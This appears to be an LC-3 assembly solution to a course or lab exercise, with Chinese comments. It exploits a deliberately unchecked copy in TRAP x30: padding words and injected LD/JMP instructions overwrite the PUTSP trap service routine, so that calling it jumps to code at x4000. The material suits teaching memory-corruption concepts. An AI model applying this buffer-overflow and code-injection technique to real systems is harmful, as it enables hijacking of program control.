.ORIG x3000
    LEA R0, ATTACK    ; R0指向攻击载荷起始地址
    TRAP x30                ; 触发漏洞：将20字节数据复制到x032C，覆盖PUTSP ISR
    TRAP x24                ; 调用被劫持的PUTSP，实际执行JMP x4000
    HALT                    ; 暂停执行

ATTACK
    ; 填充区域：覆盖x032C-x033F的原始提示消息（共20个地址）
    .FILL x9000             ; 20个填充字，避免提前触发x00结束符
    .FILL x9000
    .FILL x9000
    .FILL x9000
    .FILL x9000
    .FILL x9000
    .FILL x9000
    .FILL x9000
    .FILL x9000
    .FILL x9000
    .FILL x9000
    .FILL x9000
    .FILL x9000
    .FILL x9000
    .FILL x9000
    .FILL x9000
    .FILL x9000
    .FILL x9000
    .FILL x9000
    .FILL x9000
    
    ; 指令注入区域：覆盖PUTSP ISR起始地址x0340
    .FILL x2001             ; LD R0, #1 将R0加载为x4000
    .FILL xC000             ; JMP R0   跳转到恶意代码
    .FILL x4000             ; 目标地址：恶意代码入口
    .FILL x0000             ; 字符串结束符，停止TRAP x30复制
    .END